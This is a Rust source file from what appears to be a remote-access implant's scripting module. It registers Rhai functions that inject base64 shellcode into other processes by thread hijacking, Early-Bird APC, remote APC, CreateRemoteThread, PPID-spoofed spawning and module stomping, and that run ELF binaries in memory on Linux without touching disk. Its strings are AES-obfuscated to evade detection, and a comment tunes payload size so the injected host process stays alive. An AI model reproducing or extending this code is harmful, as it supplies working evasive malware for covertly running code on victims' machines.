// src/agent/scripting/injection.rs
use rhai::Engine;
#[cfg(feature = "dep-injection")]
use base64::{Engine as _, engine::general_purpose::STANDARD as BASE64};
use crate::strcrypt_rt;
use strcrypt::aes_str;

// ── dep-injection gate ──────────────────────────────────────────────────
// native_inject_* family. Feature ON: the real impl below. Feature OFF
// (skeleton): the same names registered as DEP_MISSING stubs (dep id
// "injectionpack"), so scripts fail at call time, never at load.

/// Register the injection group on `engine`: the real natives when the group
/// is active (compiled-in feature, or the injectionpack dep installed -
/// fix/dep-chunk-stage), otherwise DEP_MISSING stubs.
pub fn register(engine: &mut Engine) {
    // internal_memfd_exec: linux-only in-memory ELF execution (no disk touch).
    // Independent of the dep-injection feature: it is two raw syscalls.
    #[cfg(target_os = "linux")]
    engine.register_fn(&aes_str!("internal_memfd_exec"), |b64_elf: &str, argv_json: &str| -> String {
        use base64::{Engine as _, engine::general_purpose::STANDARD as B64};
        let elf = match B64.decode(b64_elf) { Ok(e) => e, Err(_) => return aes_str!("Error: bad b64").to_string() };
        let argv: Vec<String> = serde_json::from_str(argv_json).unwrap_or_default();
        unsafe {
            match crate::agent::memfd::memfd_exec_bg(&elf, &argv) {
                Ok(s) => s,
                Err(e) => format!("{}{}", aes_str!("Error: "), e),
            }
        }
    });
    #[cfg(not(target_os = "linux"))]
    engine.register_fn(&aes_str!("internal_memfd_exec"), |_b64_elf: &str, _argv_json: &str| -> String {
        aes_str!("Error: memfd exec only supported on linux").to_string()
    });
    #[cfg(target_os = "linux")]
    engine.register_fn(&aes_str!("internal_memfd_exec_file"), |path: &str, argv_json: &str| -> String {
        let argv: Vec<String> = serde_json::from_str(argv_json).unwrap_or_default();
        unsafe {
            match crate::agent::memfd::memfd_exec_file(path, &argv) {
                Ok(s) => s,
                Err(e) => format!("{}{}", aes_str!("Error: "), e),
            }
        }
    });
    #[cfg(not(target_os = "linux"))]
    engine.register_fn(&aes_str!("internal_memfd_exec_file"), |_p: &str, _a: &str| -> String {
        aes_str!("Error: memfd exec only supported on linux").to_string()
    });

    #[cfg(feature = "dep-injection")]
    if super::depstub::group_active(super::depstub::GROUP_INJECTION) {
        return register_real(engine);
    }
    register_stub(engine);
}

/// The real natives. Only compiled with the dep-injection feature
///: the crate::agent::injection backends and the
/// inmem PE/BOF/.NET loaders leave the skeleton binary entirely.
#[cfg(feature = "dep-injection")]
pub fn register_real(engine: &mut Engine) {
    engine.register_fn(&aes_str!("native_inject_remote_hijack"), |pid_str: &str, b64_code: &str| -> String {
        let pid = pid_str.parse::<u32>().unwrap_or(0);
        let shellcode = BASE64.decode(b64_code).unwrap_or_default();
        match crate::agent::injection::inject_remote_hijack(pid, &shellcode) {
            Ok(m)  => m,
            Err(e) => format!("{}{}", aes_str!("Hijack Error: "), e),
        }
    });

    // / walkthrough 3.3: Early-Bird host processes die on oversized
    // shellcode (>= ~500-650KB crashes with no WER event). Guard the
    // dangerous zone instead of silently killing the host process.
    const EB_WARN_SHELLCODE: usize = 450 * 1024;
    const EB_MAX_SHELLCODE: usize = 900 * 1024;
    engine.register_fn(&aes_str!("native_inject_spawn_early_bird"), |binary: &str, b64_code: &str| -> String {
        let shellcode = BASE64.decode(b64_code).unwrap_or_default();
        if shellcode.is_empty() {
            return format!("{}{}", aes_str!("Spawn Error: "), aes_str!("empty shellcode"));
        }
        if shellcode.len() > EB_MAX_SHELLCODE {
            return format!("{}{} ({} bytes, ceiling {}; would crash the host process)",
                aes_str!("Spawn Error: "), aes_str!("shellcode exceeds Early-Bird safe size"),
                shellcode.len(), EB_MAX_SHELLCODE);
        }
        let warn = if shellcode.len() > EB_WARN_SHELLCODE {
            format!("[!] {} bytes is in the Early-Bird crash-risk zone (>{}) - prefer a smaller payload\n",
                shellcode.len(), EB_WARN_SHELLCODE)
        } else { String::new() };
        match crate::agent::injection::inject_spawn_early_bird(binary, &shellcode) {
            Ok(m)  => format!("{}{}", warn, m),
            Err(e) => format!("{}{}", aes_str!("Spawn Error: "), e),
        }
    });

    engine.register_fn(&aes_str!("native_inject_remote_apc"), |pid_str: &str, b64_code: &str| -> String {
        let pid = pid_str.parse::<u32>().unwrap_or(0);
        let shellcode = BASE64.decode(b64_code).unwrap_or_default();
        match crate::agent::injection::inject_remote_apc(pid, &shellcode) {
            Ok(m)  => m,
            Err(e) => format!("{}{}", aes_str!("APC Error: "), e),
        }
    });

    engine.register_fn(&aes_str!("native_inject_remote_create_thread"), |pid_str: &str, b64_code: &str| -> String {
        let pid = pid_str.parse::<u32>().unwrap_or(0);
        let shellcode = BASE64.decode(b64_code).unwrap_or_default();
        match crate::agent::injection::inject_remote_create_thread(pid, &shellcode) {
            Ok(m)  => m,
            Err(e) => format!("{}{}", aes_str!("Classic Error: "), e),
        }
    });

    engine.register_fn(&aes_str!("native_inject_self"), |b64_code: &str| -> String {
        let shellcode = BASE64.decode(b64_code).unwrap_or_default();
        match crate::agent::injection::inject_self(&shellcode) {
            Ok(m)  => m,
            Err(e) => format!("{}{}", aes_str!("Self Error: "), e),
        }
    });

    engine.register_fn(&aes_str!("native_inject_spawn_advanced"), |binary: &str, ppid_str: &str, b64_code: &str| -> String {
        let ppid = ppid_str.parse::<u32>().unwrap_or(0);
        let shellcode = BASE64.decode(b64_code).unwrap_or_default();
        match crate::agent::injection::inject_spawn_advanced(binary, ppid, &shellcode) {
            Ok(m)  => m,
            Err(e) => format!("{}{}", aes_str!("Adv Spawn Error: "), e),
        }
    });

    engine.register_fn(&aes_str!("native_inject_module_stomping"), |pid_str: &str, dll_name: &str, b64_code: &str| -> String {
        let pid = pid_str.parse::<u32>().unwrap_or(0);
        let shellcode = BASE64.decode(b64_code).unwrap_or_default();
        match crate::agent::injection::inject_module_stomping(pid, dll_name, &shellcode) {
            Ok(m)  => m,
            Err(e) => format!("{}{}", aes_str!("Stomp Error: "), e),
        }
    });

    engine.register_fn(&aes_str!("native_inject_module_stomping_auto"), |pid_str: &str, b64_code: &str| -> String {
        let pid = pid_str.parse::<u32>().unwrap_or(0);
        let shellcode = BASE64.decode(b64_code).unwrap_or_default();
        match crate::agent::injection::inject_module_stomping_auto(pid, &shellcode) {
            Ok(m)  => m,
            Err(e) => format!("{}{}", aes_str!("Auto Stomp Error: "), e),
        }
    });
}

/// Skeleton stubs: every gated name returns DEP_MISSING:injectionpack.
fn register_stub(engine: &mut Engine) {
    let d = super::depstub::DEP_INJECTIONPACK;
    super::depstub::register_dep_stub(engine, d, &aes_str!("native_inject_remote_hijack"));
    super::depstub::register_dep_stub(engine, d, &aes_str!("native_inject_spawn_early_bird"));
    super::depstub::register_dep_stub(engine, d, &aes_str!("native_inject_remote_apc"));
    super::depstub::register_dep_stub(engine, d, &aes_str!("native_inject_remote_create_thread"));
    super::depstub::register_dep_stub(engine, d, &aes_str!("native_inject_self"));
    super::depstub::register_dep_stub(engine, d, &aes_str!("native_inject_spawn_advanced"));
    super::depstub::register_dep_stub(engine, d, &aes_str!("native_inject_module_stomping"));
    super::depstub::register_dep_stub(engine, d, &aes_str!("native_inject_module_stomping_auto"));
}